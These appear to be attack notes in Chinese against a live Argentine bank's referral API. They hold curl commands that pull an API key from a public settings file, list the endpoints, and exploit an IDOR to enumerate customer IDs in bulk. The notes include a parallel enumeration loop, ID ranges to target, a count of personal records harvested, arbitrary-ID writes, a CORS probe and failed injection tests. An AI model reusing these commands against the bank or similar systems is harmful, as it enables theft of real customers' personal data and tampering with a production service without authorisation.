# 入口
1) 匿名读 SPA 配置：
   curl -s --noproxy '*' https://personas.supervielle.com.ar/obi/referidos/assets/environment-specific-settings/settings.json
   → {"urlBase":"https://p294rbqm1e.execute-api.us-east-1.amazonaws.com/stage-prod/referidos","xApiKey":"<KEY>"}
2) 网关鉴权只有 x-api-key + x-canal：
   - 无 key → 403 Forbidden；缺 x-canal → 400 Missing required request parameters: [X-Canal]
   - x-canal 取 OBI 或 MOBI 均可（大小写不敏感）

# 完整路由（从 chunk 510.22663e7a530367e7.js 还原，只有这 6 个）
POST /obtener-info-referente/{id_persona}
GET  /obtener-referidos/{id_persona}?dias=<int>&estado=referido|pendiente
GET  /tyc
GET  /preguntas-frecuentes/{id}
GET  /textos
POST /aceptar-tyc   body {"id_terminos":"<x>","id_persona":<id>}
仅 stage-prod 存在；stage-dev/test/qa/uat/staging/preprod/prod/dev/api/v1 等全部 403 {"message":"Forbidden"}；/admin /swagger /upload /health 全部 403 Missing Authentication Token；PUT/DELETE/PATCH 不支持。

# 读（IDOR + PII）
curl -s --noproxy '*' -H "x-api-key: $K" -H "x-canal: OBI" \
  "https://p294rbqm1e.execute-api.us-east-1.amazonaws.com/stage-prod/referidos/obtener-referidos/$id?dias=36500"
→ 200 [{"nombre":"...","fecha":"YYYY-MM-DD","estado":"referido|pendiente"}]
→ 404 "Registro no encontrado para el cliente_id: <id>"
【口径】404 只表示未加入 referidos 计划，不是客户不存在：真实客户 11181886/17323335 也 404。不要拿它当客户号 oracle。
批量：seq a b | xargs -P 8 -n 1 ./one.sh（单请求 ~0.3-1s），实测 4000 个连续 id → 150 个 200、13 个含记录、24 条 PII，无 429。
id 建议从 12,000,000 起的连号段取样（12100000 附近入册率 ~3.7%）。

# 写（任意 id，幂等持久化）
curl -s --noproxy '*' -X POST -H "x-api-key: $K" -H "x-canal: OBI" \
  "https://p294rbqm1e.execute-api.us-east-1.amazonaws.com/stage-prod/referidos/obtener-info-referente/$id"
→ 200 {"url":"https://hacetecliente.supervielle.com.ar/onboarding/...utm_term=<UUID>","url_jubilados":"...?idpersona=$id"}
同一 id 重复调用 UUID 不变；id=0、不存在 id 也成功。
POST /aceptar-tyc {"id_terminos":"1","id_persona":<任意/字符串/对象>} → 200 {"mensage":"Terminos aceptados"}（无归属/类型/存在性校验）。

# CORS
OPTIONS 任一写端点 + Origin: https://evil.example → 200 access-control-allow-origin:* / allow-headers:* / allow-methods: OPTIONS,POST。

# 注入/扩展结论（已证否，别再走）
路径 id 加 ' / AND / OR / UNION / SLEEP(5) 全部 0.5-1.1s 内 502 {"message":"Internal server error"}，无计时/报错外带；dias 非数字快速 502；estado 注入串按字符串等值过滤 200 []。该面拿不到命令执行。